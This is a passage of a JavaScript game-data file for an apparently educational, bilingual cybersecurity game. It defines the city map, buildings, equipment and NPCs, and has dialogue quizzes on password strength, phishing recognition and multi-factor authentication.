// ============================================
// CyberQuest - Complete Game Data (Expanded + Bilingual)
// ============================================

// --- Map Configuration (60x60 grid) ---
export const MAP_CONFIG = {
  width: 60, height: 60, tileSize: 2,
  TILES: { GRASS: 0, PATH: 1, WATER: 2, BUILDING_FLOOR: 3, TREE: 4, WALL: 5, DARK_PATH: 6, FLOWER: 7, SIDEWALK: 8 }
};

// --- Area Definitions ---
export const AREAS = {
  TOWN_SQUARE:   { x: 24, z: 24, w: 12, h: 12, name: { en: 'Town Square', pt: 'Pra\u00e7a Central' }, musicTrack: 'main' },
  OFFICE:        { x: 36, z: 8, w: 18, h: 18, name: { en: 'Office District', pt: 'Distrito Empresarial' }, musicTrack: 'main' },
  TRAINING:      { x: 2, z: 6, w: 16, h: 12, name: { en: 'Training Center', pt: 'Centro de Treinamento' }, musicTrack: 'training' },
  RESIDENTIAL:   { x: 18, z: 46, w: 24, h: 12, name: { en: 'Residential Area', pt: '\u00c1rea Residencial' }, musicTrack: 'ambient' },
  DIGITAL_FOREST:{ x: 2, z: 24, w: 16, h: 16, name: { en: 'Digital Forest', pt: 'Floresta Digital' }, musicTrack: 'ambient' },
  DARK_ALLEY:    { x: 42, z: 36, w: 16, h: 14, name: { en: 'Dark Alley', pt: 'Beco Escuro' }, musicTrack: 'dark' },
  DATA_CENTER:   { x: 8, z: 2, w: 20, h: 10, name: { en: 'Data Center', pt: 'Centro de Dados' }, musicTrack: 'main' },
  POLICE:        { x: 36, z: 16, w: 18, h: 10, name: { en: 'Police Station', pt: 'Delegacia' }, musicTrack: 'main' },
  MARKETPLACE:   { x: 2, z: 36, w: 16, h: 14, name: { en: 'Marketplace', pt: 'Mercado' }, musicTrack: 'main' },
  UNIVERSITY:    { x: 2, z: 14, w: 12, h: 10, name: { en: 'University', pt: 'Universidade' }, musicTrack: 'training' },
  HOSPITAL:      { x: 32, z: 46, w: 12, h: 12, name: { en: 'Hospital', pt: 'Hospital' }, musicTrack: 'ambient' },
  SERVER_ROOM:   { x: 18, z: 2, w: 10, h: 10, name: { en: 'Server Room', pt: 'Sala de Servidores' }, musicTrack: 'dark' },
  GATE_AREA:     { x: 26, z: 0, w: 8, h: 4, name: { en: 'City Gate', pt: 'Port\u00e3o da Cidade' }, musicTrack: 'main' },
};

// --- Gate (North Wall to Village) ---
export const GATE = {
  x: 28, z: 1, w: 4,
  pillarLeft: 27, pillarRight: 32,
  label: { en: 'City Gate', pt: 'Portão da Cidade' },
};

// --- Buildings (City Grid Layout) ---
export const BUILDINGS = [
  // === North Zone (z: 4-14) - Critical Infrastructure ===
  { x: 10, z: 4, w: 6, d: 4, h: 6, color: 0x334466, label: { en: 'Data Center', pt: 'Data Center' }, enterable: true, interiorId: 'data_center' },
  { x: 20, z: 4, w: 5, d: 4, h: 5, color: 0x2a3a4a, label: { en: 'Server Room', pt: 'Sala de Servidores' }, enterable: true, interiorId: 'server_room' },

  // === East Zone (z: 10-24) - Business / Security ===
  { x: 38, z: 10, w: 7, d: 5, h: 7, color: 0x4466aa, label: { en: 'CyberCorp HQ', pt: 'CyberCorp QG' }, enterable: true, interiorId: 'office_hq' },
  { x: 38, z: 18, w: 6, d: 5, h: 5, color: 0x445588, label: { en: 'Cyber Police HQ', pt: 'Pol\u00edcia Cibern\u00e9tica' }, enterable: true, interiorId: 'police_hq' },
  { x: 48, z: 10, w: 4, d: 3, h: 8, color: 0x556699, label: { en: 'Office Tower A', pt: 'Torre de Escrit\u00f3rios A' }, enterable: false, interiorId: undefined },
  { x: 48, z: 16, w: 4, d: 3, h: 4, color: 0x667788, label: { en: 'Security Firm', pt: 'Firma de Seguran\u00e7a' }, enterable: false, interiorId: undefined },

  // === Center (z: 24-36) - Town Square ===
  { x: 28, z: 28, w: 2, d: 2, h: 1.5, color: 0x88aacc, label: { en: 'Fountain', pt: 'Fonte' }, enterable: false, interiorId: undefined },

  // === West Zone (z: 8-24) - Education ===
  { x: 4, z: 8, w: 6, d: 5, h: 5, color: 0x448844, label: { en: 'Training Center', pt: 'Centro de Treinamento' }, enterable: true, interiorId: 'training_main' },
  { x: 4, z: 16, w: 5, d: 4, h: 4, color: 0x446644, label: { en: 'Security University', pt: 'Universidade de Seguran\u00e7a' }, enterable: false, interiorId: undefined },
  { x: 12, z: 8, w: 4, d: 3, h: 4, color: 0x558855, label: { en: 'Library', pt: 'Biblioteca' }, enterable: false, interiorId: undefined },

  // === South-West (z: 36-48) - Commerce ===
  { x: 4, z: 38, w: 5, d: 4, h: 4, color: 0xaa8844, label: { en: 'Tech Shop', pt: 'Loja Tech' }, enterable: true, interiorId: 'tech_shop' },
  { x: 12, z: 38, w: 3, d: 3, h: 3, color: 0xbb9955, label: { en: 'Market Stall A', pt: 'Barraca A' }, enterable: false, interiorId: undefined },
  { x: 12, z: 44, w: 3, d: 3, h: 3, color: 0xcc9966, label: { en: 'Market Stall B', pt: 'Barraca B' }, enterable: false, interiorId: undefined },
  { x: 4, z: 44, w: 4, d: 3, h: 3, color: 0x996644, label: { en: 'Cafe', pt: 'Caf\u00e9' }, enterable: false, interiorId: undefined },

  // === South-East (z: 36-50) - Dark Side ===
  { x: 44, z: 38, w: 4, d: 4, h: 3, color: 0x332244, label: { en: 'Hacker Den', pt: 'Covil Hacker' }, enterable: false, interiorId: undefined },
  { x: 50, z: 38, w: 4, d: 4, h: 5, color: 0x443355, label: { en: 'Suspicious Warehouse', pt: 'Armaz\u00e9m Suspeito' }, enterable: false, interiorId: undefined },
  { x: 44, z: 44, w: 5, d: 3, h: 4, color: 0x554466, label: { en: 'Abandoned Building', pt: 'Pr\u00e9dio Abandonado' }, enterable: false, interiorId: undefined },

  // === South (z: 48-56) - Residential / Hospital ===
  { x: 20, z: 48, w: 4, d: 3, h: 6, color: 0x886655, label: { en: 'Apartment A', pt: 'Apartamento A' }, enterable: false, interiorId: undefined },
  { x: 26, z: 48, w: 4, d: 3, h: 5, color: 0x887766, label: { en: 'Apartment B', pt: 'Apartamento B' }, enterable: false, interiorId: undefined },
  { x: 34, z: 48, w: 6, d: 4, h: 5, color: 0xddddee, label: { en: 'Hospital', pt: 'Hospital' }, enterable: false, interiorId: undefined },
];

// --- Interiors ---
// Tile key: 0=floor, 1=wall, 2=desk, 3=terminal, 4=server rack,
//           5=bookshelf, 6=chair, 7=filing cabinet, 8=plant pot,
//           9=whiteboard, 10=coffee machine, 11=water cooler
export const INTERIORS = {
  office_hq: {
    id: 'office_hq', name: { en: 'CyberCorp HQ', pt: 'CyberCorp QG' },
    width: 10, height: 10, spawnX: 5, spawnZ: 9,
    tiles: [
      [1,1,1,1,1,1,1,1,1,1],
      [1,8,0,9,0,0,9,0,8,1],
      [1,0,2,6,0,0,6,2,0,1],
      [1,7,0,0,0,0,0,0,7,1],
      [1,0,0,6,3,0,6,0,0,1],
      [1,0,0,0,0,0,0,0,0,1],
      [1,5,0,2,6,0,2,0,5,1],
      [1,0,0,0,0,0,0,0,0,1],
      [1,10,0,0,0,0,0,11,0,1],
      [1,1,1,1,0,0,1,1,1,1],
    ],
    terminalsInside: [{ x: 4, z: 4, scenarioId: 'malware_hunt' }],
    npcsInside: [],
  },
  training_main: {
    id: 'training_main', name: { en: 'Training Center', pt: 'Centro de Treinamento' },
    width: 10, height: 10, spawnX: 5, spawnZ: 9,
    tiles: [
      [1,1,1,1,1,1,1,1,1,1],
      [1,9,0,0,0,0,0,0,9,1],
      [1,0,2,6,0,0,2,6,0,1],
      [1,0,2,6,0,0,2,6,0,1],
      [1,0,0,0,0,0,0,0,0,1],
      [1,5,0,0,3,0,0,0,5,1],
      [1,0,0,0,0,0,0,0,0,1],
      [1,8,0,0,0,0,0,0,8,1],
      [1,0,0,10,0,0,11,0,0,1],
      [1,1,1,1,0,0,1,1,1,1],
    ],
    terminalsInside: [{ x: 4, z: 5, scenarioId: 'network_monitor' }],
    npcsInside: [],
  },
  police_hq: {
    id: 'police_hq', name: { en: 'Cyber Police HQ', pt: 'Pol\u00edcia Cibern\u00e9tica' },
    width: 10, height: 10, spawnX: 5, spawnZ: 9,
    tiles: [
      [1,1,1,1,1,1,1,1,1,1],
      [1,7,7,0,0,0,0,7,7,1],
      [1,0,2,6,0,0,6,2,0,1],
      [1,0,0,0,0,0,0,0,0,1],
      [1,8,0,0,9,0,0,0,8,1],
      [1,1,0,0,0,0,0,0,1,1],
      [1,0,0,6,3,0,6,0,0,1],
      [1,5,0,0,0,0,0,0,5,1],
      [1,0,0,0,0,0,0,11,0,1],
      [1,1,1,1,0,0,1,1,1,1],
    ],
    terminalsInside: [{ x: 4, z: 6, scenarioId: 'security_audit' }],
    npcsInside: [],
  },
  data_center: {
    id: 'data_center', name: { en: 'Data Center', pt: 'Data Center' },
    width: 10, height: 10, spawnX: 5, spawnZ: 9,
    tiles: [
      [1,1,1,1,1,1,1,1,1,1],
      [1,4,0,4,0,0,4,0,4,1],
      [1,4,0,4,0,0,4,0,4,1],
      [1,0,0,0,0,0,0,0,0,1],
      [1,4,0,4,0,0,4,0,4,1],
      [1,4,0,4,3,0,4,0,4,1],
      [1,0,0,0,0,0,0,0,0,1],
      [1,0,0,6,3,0,6,0,0,1],
      [1,10,0,0,0,0,0,11,0,1],
      [1,1,1,1,0,0,1,1,1,1],
    ],
    terminalsInside: [
      { x: 4, z: 5, scenarioId: 'security_audit' },
      { x: 4, z: 7, scenarioId: 'network_monitor' },
    ],
    npcsInside: [],
  },
  tech_shop: {
    id: 'tech_shop', name: { en: 'Tech Shop', pt: 'Loja Tech' },
    width: 8, height: 8, spawnX: 4, spawnZ: 7,
    tiles: [
      [1,1,1,1,1,1,1,1],
      [1,5,0,0,0,0,5,1],
      [1,0,2,2,2,2,0,1],
      [1,0,0,0,0,0,0,1],
      [1,8,0,0,0,0,8,1],
      [1,0,2,0,0,2,0,1],
      [1,0,0,0,0,0,0,1],
      [1,1,1,0,0,1,1,1],
    ],
    terminalsInside: [],
    npcsInside: [],
  },
  server_room: {
    id: 'server_room', name: { en: 'Server Room', pt: 'Sala de Servidores' },
    width: 8, height: 8, spawnX: 4, spawnZ: 7,
    tiles: [
      [1,1,1,1,1,1,1,1],
      [1,4,4,0,0,4,4,1],
      [1,4,4,0,0,4,4,1],
      [1,0,0,0,0,0,0,1],
      [1,4,4,3,0,4,4,1],
      [1,0,0,0,0,0,0,1],
      [1,10,0,0,0,0,7,1],
      [1,1,1,0,0,1,1,1],
    ],
    terminalsInside: [{ x: 3, z: 4, scenarioId: 'security_audit' }],
    npcsInside: [],
  },
};

// --- Character Classes ---
export const CHARACTER_CLASSES = [
  { id: 'cyber_agent', color: 0x2266cc, accent: 0x00aaff, stats: { defense: 5, detection: 5, attack: 5, crypto: 5, stealth: 5 }, startEquipment: 'basic_scanner' },
  { id: 'network_guardian', color: 0x22aa66, accent: 0x88ff44, stats: { defense: 15, detection: 5, attack: 0, crypto: 5, stealth: 0 }, startEquipment: 'firewall_shield' },
  { id: 'data_analyst', color: 0x8844cc, accent: 0xcc88ff, stats: { defense: 0, detection: 15, attack: 5, crypto: 5, stealth: 0 }, startEquipment: 'data_lens' },
  { id: 'ethical_hacker', color: 0xcc2244, accent: 0xff4466, stats: { defense: 0, detection: 5, attack: 15, crypto: 5, stealth: 0 }, startEquipment: 'exploit_kit' },
];

// --- Equipment ---
export const EQUIPMENT_ITEMS = [
  { id: 'basic_scanner', name: { en: 'Basic Scanner', pt: 'Scanner B\u00e1sico' }, description: { en: 'A basic threat detection tool.', pt: 'Ferramenta b\u00e1sica de detec\u00e7\u00e3o.' }, slot: 'tool', rarity: 'common', requiredLevel: 1, stats: { detection: 5 }, icon: '\ud83d\udd0d' },
  { id: 'data_lens', name: { en: 'Data Lens', pt: 'Lente de Dados' }, description: { en: 'Analyzes data patterns and encryption.', pt: 'Analisa padr\u00f5es de dados e criptografia.' }, slot: 'tool', rarity: 'common', requiredLevel: 1, stats: { detection: 5, crypto: 5 }, icon: '\ud83d\udd0e' },
  { id: 'exploit_kit', name: { en: 'Exploit Kit', pt: 'Kit de Exploits' }, description: { en: 'Authorized penetration testing tools.', pt: 'Ferramentas autorizadas de pentest.' }, slot: 'tool', rarity: 'common', requiredLevel: 1, stats: { attack: 5, detection: 5 }, icon: '\u26a1' },
  { id: 'firewall_shield', name: { en: 'Firewall Shield', pt: 'Escudo Firewall' }, description: { en: 'Personal firewall protection.', pt: 'Prote\u00e7\u00e3o de firewall pessoal.' }, slot: 'defense', rarity: 'common', requiredLevel: 1, stats: { defense: 10 }, icon: '\ud83d\udee1\ufe0f' },
  { id: 'vpn_token', name: { en: 'VPN Token', pt: 'Token VPN' }, description: { en: 'Encrypted tunnel access device.', pt: 'Dispositivo de acesso via t\u00fanel criptografado.' }, slot: 'access', rarity: 'common', requiredLevel: 2, stats: { stealth: 10 }, icon: '\ud83d\udd11' },
  { id: 'encryption_key', name: { en: 'Encryption Key', pt: 'Chave de Criptografia' }, description: { en: 'Advanced AES-256 encryption module.', pt: 'M\u00f3dulo avan\u00e7ado de criptografia AES-256.' }, slot: 'access', rarity: 'rare', requiredLevel: 3, stats: { crypto: 10, stealth: 5 }, icon: '\ud83d\udd10' },
  { id: 'advanced_antivirus', name: { en: 'Advanced Antivirus', pt: 'Antiv\u00edrus Avan\u00e7ado' }, description: { en: 'Next-gen threat protection suite.', pt: 'Suite de prote\u00e7\u00e3o contra amea\u00e7as de \u00faltima gera\u00e7\u00e3o.' }, slot: 'defense', rarity: 'rare', requiredLevel: 3, stats: { defense: 15, detection: 5 }, icon: '\ud83d\udee1\ufe0f' },
  { id: 'pentest_toolkit', name: { en: 'Pentest Toolkit', pt: 'Kit de Pentest' }, description: { en: 'Professional penetration testing suite.', pt: 'Suite profissional de testes de penetra\u00e7\u00e3o.' }, slot: 'tool', rarity: 'rare', requiredLevel: 4, stats: { attack: 15, detection: 10 }, icon: '\ud83d\udd27' },
  { id: 'network_monitor', name: { en: 'Network Monitor', pt: 'Monitor de Rede' }, description: { en: 'Real-time network traffic analyzer.', pt: 'Analisador de tr\u00e1fego de rede em tempo real.' }, slot: 'tool', rarity: 'rare', requiredLevel: 4, stats: { detection: 15, defense: 5 }, icon: '\ud83d\udce1' },
  { id: 'incident_response_kit', name: { en: 'IR Kit', pt: 'Kit de Resposta a Incidentes' }, description: { en: 'Complete incident response toolkit.', pt: 'Kit completo de resposta a incidentes.' }, slot: 'tool', rarity: 'rare', requiredLevel: 5, stats: { defense: 10, detection: 10, attack: 10 }, icon: '\ud83d\udea8' },
  { id: 'zero_day_scanner', name: { en: 'Zero-Day Scanner', pt: 'Scanner Zero-Day' }, description: { en: 'Detects unknown vulnerabilities.', pt: 'Detecta vulnerabilidades desconhecidas.' }, slot: 'tool', rarity: 'epic', requiredLevel: 6, stats: { detection: 25, attack: 10 }, icon: '\ud83d\udc8e' },
  { id: 'quantum_encryptor', name: { en: 'Quantum Encryptor', pt: 'Encriptador Qu\u00e2ntico' }, description: { en: 'Quantum-resistant encryption device.', pt: 'Dispositivo de criptografia resistente a quantum.' }, slot: 'access', rarity: 'epic', requiredLevel: 7, stats: { crypto: 20, defense: 15 }, icon: '\ud83c\udf00' },
  { id: 'soc_analyst_badge', name: { en: 'SOC Analyst Badge', pt: 'Distintivo SOC' }, description: { en: 'Security Operations Center analyst certification.', pt: 'Certifica\u00e7\u00e3o de analista do Centro de Opera\u00e7\u00f5es de Seguran\u00e7a.' }, slot: 'badge', rarity: 'rare', requiredLevel: 5, stats: { defense: 10, detection: 10, attack: 10, crypto: 10, stealth: 10 }, icon: '\ud83c\udfc5' },
  { id: 'white_hat_badge', name: { en: 'White Hat Badge', pt: 'Distintivo White Hat' }, description: { en: 'Master ethical hacker recognition.', pt: 'Reconhecimento de mestre hacker \u00e9tico.' }, slot: 'badge', rarity: 'epic', requiredLevel: 7, stats: { attack: 20, detection: 20 }, icon: '\ud83c\udf96\ufe0f' },
  { id: 'ciso_badge', name: { en: 'CISO Badge', pt: 'Distintivo CISO' }, description: { en: 'Chief Information Security Officer authority.', pt: 'Autoridade de Diretor de Seguran\u00e7a da Informa\u00e7\u00e3o.' }, slot: 'badge', rarity: 'legendary', requiredLevel: 9, stats: { defense: 15, detection: 15, attack: 15, crypto: 15, stealth: 15 }, icon: '\ud83d\udc51' },
];

// --- NPC Data (positions updated for new city grid layout) ---
export const NPC_DATA = [
  { id: 'security_officer', name: 'Officer Shield', position: { x: 30, z: 30 }, color: 0x2266cc, accentColor: 0xffcc00, role: { en: 'Security Officer', pt: 'Oficial de Seguran\u00e7a' }, area: 'TOWN_SQUARE', dialogueId: 'officer_shield_intro', questId: 'quest_orientation', hasHat: true },
  { id: 'professor', name: 'Prof. Cipher', position: { x: 8, z: 14 }, color: 0x22aa66, accentColor: 0xffffff, role: { en: 'Training Instructor', pt: 'Instrutor de Treinamento' }, area: 'TRAINING', dialogueId: 'professor_intro', questId: 'quest_password', hasGlasses: true },
  { id: 'email_inspector', name: 'Agent Proxy', position: { x: 36, z: 12 }, color: 0x4488cc, accentColor: 0x00ff88, role: { en: 'Email Security Analyst', pt: 'Analista de Seguran\u00e7a de E-mail' }, area: 'OFFICE', dialogueId: 'proxy_intro', questId: 'quest_phishing', hasHat: true },
  { id: 'mfa_expert', name: 'Dr. Token', position: { x: 46, z: 12 }, color: 0x8844cc, accentColor: 0x00ffcc, role: { en: 'Auth Expert', pt: 'Expert em Autentica\u00e7\u00e3o' }, area: 'OFFICE', dialogueId: 'token_intro', questId: 'quest_mfa', hasGlasses: true },
  { id: 'social_engineer', name: 'Mysterious Stranger', position: { x: 43, z: 37 }, color: 0x882244, accentColor: 0xff4444, role: { en: '???', pt: '???' }, area: 'DARK_ALLEY', dialogueId: 'stranger_intro', questId: null, isSuspicious: true },
  { id: 'hacker_reformed', name: 'WhiteHat', position: { x: 49, z: 43 }, color: 0x444444, accentColor: 0x00ff00, role: { en: 'Reformed Hacker', pt: 'Hacker Reformado' }, area: 'DARK_ALLEY', dialogueId: 'whitehat_intro', questId: 'quest_social_eng' },
  { id: 'resident_alice', name: 'Alice', position: { x: 22, z: 52 }, color: 0xcc6688, accentColor: 0xffaacc, role: { en: 'Home User', pt: 'Usu\u00e1ria Dom\u00e9stica' }, area: 'RESIDENTIAL', dialogueId: 'alice_intro', questId: 'quest_home_security' },
  { id: 'forest_guardian', name: 'Firewall', position: { x: 8, z: 30 }, color: 0x228844, accentColor: 0x88ff44, role: { en: 'Network Guardian', pt: 'Guardi\u00e3o da Rede' }, area: 'DIGITAL_FOREST', dialogueId: 'firewall_intro', questId: 'quest_network' },
  { id: 'detective_maria', name: 'Det. Maria', position: { x: 36, z: 20 }, color: 0x2244aa, accentColor: 0xccddff, role: { en: 'Cyber Detective', pt: 'Detetive Cibern\u00e9tica' }, area: 'POLICE', dialogueId: 'detective_intro', questId: 'quest_incident_response', hasHat: true },
  { id: 'vendor_byte', name: 'Byte', position: { x: 10, z: 40 }, color: 0xaaaa22, accentColor: 0xffdd00, role: { en: 'Equipment Vendor', pt: 'Vendedor de Equipamentos' }, area: 'MARKETPLACE', dialogueId: 'vendor_intro', questId: null, isShopkeeper: true },
  { id: 'sysadmin_root', name: 'Root', position: { x: 17, z: 6 }, color: 0x224466, accentColor: 0x44ccff, role: { en: 'Sysadmin', pt: 'Administrador de Sistemas' }, area: 'DATA_CENTER', dialogueId: 'sysadmin_intro', questId: 'quest_server_breach', hasGlasses: true },
  { id: 'nurse_recovery', name: 'Nurse Ana', position: { x: 34, z: 53 }, color: 0xcc4444, accentColor: 0xffffff, role: { en: 'Recovery Specialist', pt: 'Especialista em Recupera\u00e7\u00e3o' }, area: 'HOSPITAL', dialogueId: 'nurse_intro', questId: 'quest_scam_victim' },
  { id: 'intern_kim', name: 'Kim', position: { x: 46, z: 14 }, color: 0x66aacc, accentColor: 0xaaddff, role: { en: 'IT Intern', pt: 'Estagi\u00e1rio de TI' }, area: 'OFFICE', dialogueId: 'intern_intro', questId: 'quest_find_malware' },
  { id: 'prof_networks', name: 'Prof. Mesh', position: { x: 10, z: 18 }, color: 0x886644, accentColor: 0xddbb88, role: { en: 'Network Professor', pt: 'Professor de Redes' }, area: 'UNIVERSITY', dialogueId: 'prof_mesh_intro', questId: 'quest_advanced_network', hasGlasses: true },
  { id: 'informant', name: 'Shadow', position: { x: 43, z: 46 }, color: 0x333333, accentColor: 0x666666, role: { en: 'Informant', pt: 'Informante' }, area: 'DARK_ALLEY', dialogueId: 'informant_talk', questId: null, isSuspicious: true },
];

// --- Dialogue Trees ---
export const DIALOGUES = {
  officer_shield_intro: {
    speaker: { en: 'Officer Shield', pt: 'Oficial Shield' },
    nodes: [
      { id: 'start', text: { en: "Welcome, recruit! I'm Officer Shield, head of CyberCity security.", pt: "Bem-vindo, recruta! Sou o Oficial Shield, chefe de seguran\u00e7a de CyberCity." }, next: 'intro2' },
      { id: 'intro2', text: { en: "Our digital city is under constant threat. Phishing, weak passwords, social engineering... We need your help!", pt: "Nossa cidade digital est\u00e1 sob amea\u00e7a constante. Phishing, senhas fracas, engenharia social... Precisamos da sua ajuda!" }, next: 'intro3' },
      { id: 'intro3', text: { en: "Your mission: learn about cybersecurity and protect our citizens. Ready?", pt: "Sua miss\u00e3o: aprender sobre seguran\u00e7a cibern\u00e9tica e proteger nossos cidad\u00e3os. Pronto?" },
        choices: [
          { text: { en: "I'm ready! Let's secure this city!", pt: "Estou pronto! Vamos proteger esta cidade!" }, next: 'accept', effect: { type: 'startQuest', questId: 'quest_orientation' } },
          { text: { en: "Tell me more about the threats.", pt: "Me conte mais sobre as amea\u00e7as." }, next: 'more_info' },
        ],
      },
      { id: 'more_info', text: { en: "Smart! Always gather intel before acting. Visit the Training Center to the west - Prof. Cipher teaches the basics. The Data Center to the north has critical servers. And watch the Dark Alley to the southeast...", pt: "Inteligente! Sempre colete informa\u00e7\u00f5es antes de agir. Visite o Centro de Treinamento a oeste - Prof. Cipher ensina o b\u00e1sico. O Data Center ao norte tem servidores cr\u00edticos. E cuidado com o Beco Escuro ao sudeste..." }, next: 'accept' },
      { id: 'accept', text: { en: "Explore all districts, talk to everyone, and visit the Tech Market for equipment. Good luck, Agent!", pt: "Explore todos os distritos, fale com todos, e visite o Mercado Tech para equipamentos. Boa sorte, Agente!" }, next: null },
    ],
  },
  professor_intro: {
    speaker: { en: 'Prof. Cipher', pt: 'Prof. Cipher' },
    nodes: [
      { id: 'start', text: { en: "Ah, a new student! Welcome to the Training Center. Today: PASSWORD SECURITY.", pt: "Ah, um novo aluno! Bem-vindo ao Centro de Treinamento. Hoje: SEGURAN\u00c7A DE SENHAS." }, next: 'quiz1' },
      { id: 'quiz1', text: { en: "Which is the STRONGEST password?", pt: "Qual \u00e9 a senha MAIS FORTE?" },
        choices: [
          { text: { en: "password123", pt: "password123" }, next: 'wrong1', effect: { type: 'xp', amount: -5 } },
          { text: { en: "MyD0g$N4me!2024", pt: "MyD0g$N4me!2024" }, next: 'correct1', effect: { type: 'xp', amount: 20 } },
          { text: { en: "qwerty", pt: "qwerty" }, next: 'wrong1', effect: { type: 'xp', amount: -5 } },
        ],
      },
      { id: 'correct1', text: { en: "Excellent! Strong passwords use uppercase, lowercase, numbers, and special characters. 12+ characters minimum.", pt: "Excelente! Senhas fortes usam mai\u00fasculas, min\u00fasculas, n\u00fameros e caracteres especiais. M\u00ednimo de 12 caracteres." }, next: 'quiz2' },
      { id: 'wrong1', text: { en: "That's weak and easily guessable! A strong password should mix character types and be 12+ characters long.", pt: "Essa \u00e9 fraca e f\u00e1cil de adivinhar! Uma senha forte deve misturar tipos de caracteres e ter 12+ caracteres." }, next: 'quiz2' },
      { id: 'quiz2', text: { en: "Best way to manage multiple passwords?", pt: "Melhor forma de gerenciar m\u00faltiplas senhas?" },
        choices: [
          { text: { en: "Sticky notes on monitor", pt: "Post-its no monitor" }, next: 'wrong2', effect: { type: 'security', amount: -10 } },
          { text: { en: "Password manager", pt: "Gerenciador de senhas" }, next: 'correct2', effect: { type: 'xp', amount: 25 } },
          { text: { en: "Same password everywhere", pt: "Mesma senha em tudo" }, next: 'wrong2', effect: { type: 'security', amount: -15 } },
        ],
      },
      { id: 'correct2', text: { en: "Perfect! Password managers generate unique, strong passwords for every account.", pt: "Perfeito! Gerenciadores de senha criam senhas \u00fanicas e fortes para cada conta." }, next: 'complete', effect: { type: 'completeQuest', questId: 'quest_password' } },
      { id: 'wrong2', text: { en: "Risky! Use a password manager - it stores unique passwords for each account securely.", pt: "Arriscado! Use um gerenciador de senhas - ele armazena senhas \u00fanicas para cada conta com seguran\u00e7a." }, next: 'complete', effect: { type: 'completeQuest', questId: 'quest_password' } },
      { id: 'complete', text: { en: "Password training complete! Remember: unique complex passwords + password manager = security!", pt: "Treinamento de senhas conclu\u00eddo! Lembre-se: senhas \u00fanicas complexas + gerenciador = seguran\u00e7a!" }, next: null },
    ],
  },
  proxy_intro: {
    speaker: { en: 'Agent Proxy', pt: 'Agente Proxy' },
    nodes: [
      { id: 'start', text: { en: "We intercepted suspicious emails. Help me identify the phishing attempts!", pt: "Interceptamos e-mails suspeitos. Me ajude a identificar os phishing!" }, next: 'email1', effect: { type: 'startQuest', questId: 'quest_phishing' } },
      { id: 'email1', text: { en: "EMAIL #1: From: security@bankk-alert.com \u2014 URGENT! Account locked! Click to verify!", pt: "EMAIL #1: De: security@bankk-alert.com \u2014 URGENTE! Conta bloqueada! Clique para verificar!" },
        choices: [
          { text: { en: "PHISHING!", pt: "PHISHING!" }, next: 'e1ok', effect: { type: 'xp', amount: 20 } },
          { text: { en: "Looks legitimate", pt: "Parece leg\u00edtimo" }, next: 'e1bad', effect: { type: 'security', amount: -15 } },
        ],
      },
      { id: 'e1ok', text: { en: "Correct! Misspelled domain 'bankk', urgent language, suspicious link. Classic phishing!", pt: "Correto! Dom\u00ednio com erro 'bankk', linguagem urgente, link suspeito. Phishing cl\u00e1ssico!" }, next: 'email2' },
      { id: 'e1bad', text: { en: "That's phishing! Notice: misspelled domain, urgency tactics, and suspicious link.", pt: "\u00c9 phishing! Observe: dom\u00ednio com erro, t\u00e1ticas de urg\u00eancia e link suspeito." }, next: 'email2' },
      { id: 'email2', text: { en: "EMAIL #2: From: helpdesk@micros0ft.com \u2014 Password expires today! Update: bit.ly/ms-update", pt: "EMAIL #2: De: helpdesk@micros0ft.com \u2014 Senha expira hoje! Atualize: bit.ly/ms-update" },
        choices: [
          { text: { en: "PHISHING!", pt: "PHISHING!" }, next: 'e2ok', effect: { type: 'xp', amount: 25 } },
          { text: { en: "Looks legitimate", pt: "Parece leg\u00edtimo" }, next: 'e2bad', effect: { type: 'security', amount: -20 } },
        ],
      },
      { id: 'e2ok', text: { en: "Excellent! 'micros0ft' uses zero for O, shortened URL hides destination. Well spotted!", pt: "Excelente! 'micros0ft' usa zero no lugar do O, URL encurtada esconde o destino. Bem visto!" }, next: 'complete', effect: { type: 'completeQuest', questId: 'quest_phishing' } },
      { id: 'e2bad', text: { en: "That's phishing! 'micros0ft' has a zero, shortened URL hides the real site. Always check carefully!", pt: "\u00c9 phishing! 'micros0ft' tem um zero, URL encurtada esconde o site real. Sempre verifique!" }, next: 'complete', effect: { type: 'completeQuest', questId: 'quest_phishing' } },
      { id: 'complete', text: { en: "Training done! Always verify sender addresses and hover over links before clicking.", pt: "Treinamento conclu\u00eddo! Sempre verifique endere\u00e7os de remetentes e passe o mouse sobre links antes de clicar." }, next: null },
    ],
  },
  token_intro: {
    speaker: { en: 'Dr. Token', pt: 'Dr. Token' },
    nodes: [
      { id: 'start', text: { en: "Passwords alone aren't enough. Multi-Factor Authentication adds extra security layers.", pt: "Senhas sozinhas n\u00e3o s\u00e3o suficientes. A Autentica\u00e7\u00e3o Multifator adiciona camadas extras de seguran\u00e7a." }, next: 'quiz1', effect: { type: 'startQuest', questId: 'quest_mfa' } },
      { id: 'quiz1', text: { en: "Which is a valid second factor?", pt: "Qual \u00e9 um segundo fator v\u00e1lido?" },
        choices: [
          { text: { en: "A second password", pt: "Uma segunda senha" }, next: 'wrong', effect: { type: 'xp', amount: -5 } },
          { text: { en: "Authenticator app code", pt: "C\u00f3digo do app autenticador" }, next: 'correct', effect: { type: 'xp', amount: 20 } },
        ],
      },
      { id: 'correct', text: { en: "Right! MFA uses different factor TYPES: something you KNOW + HAVE + ARE.", pt: "Certo! MFA usa TIPOS diferentes de fatores: algo que voc\u00ea SABE + TEM + \u00c9." }, next: 'quiz2' },
      { id: 'wrong', text: { en: "Two passwords is still just 'something you know'. MFA needs DIFFERENT types!", pt: "Duas senhas ainda \u00e9 s\u00f3 'algo que voc\u00ea sabe'. MFA precisa de TIPOS diferentes!" }, next: 'quiz2' },
      { id: 'quiz2', text: { en: "You get an unsolicited MFA code. What do you do?", pt: "Voc\u00ea recebe um c\u00f3digo MFA que n\u00e3o pediu. O que faz?" },
        choices: [
          { text: { en: "Ignore it", pt: "Ignorar" }, next: 'wrong2', effect: { type: 'security', amount: -10 } },
          { text: { en: "Change password and report it", pt: "Mudar senha e reportar" }, next: 'correct2', effect: { type: 'xp', amount: 30 } },
        ],
      },
      { id: 'correct2', text: { en: "Outstanding! An unsolicited code means someone has your password. Change it immediately!", pt: "Excelente! Um c\u00f3digo n\u00e3o solicitado significa que algu\u00e9m tem sua senha. Mude imediatamente!" }, next: 'complete', effect: { type: 'completeQuest', questId: 'quest_mfa' } },
      { id: 'wrong2', text: { en: "Dangerous! An unexpected MFA code means your password is compromised. Act fast!", pt: "Perigoso! Um c\u00f3digo MFA inesperado significa que sua senha foi comprometida. Aja r\u00e1pido!" }, next: 'complete', effect: { type: 'completeQuest', questId: 'quest_mfa' } },
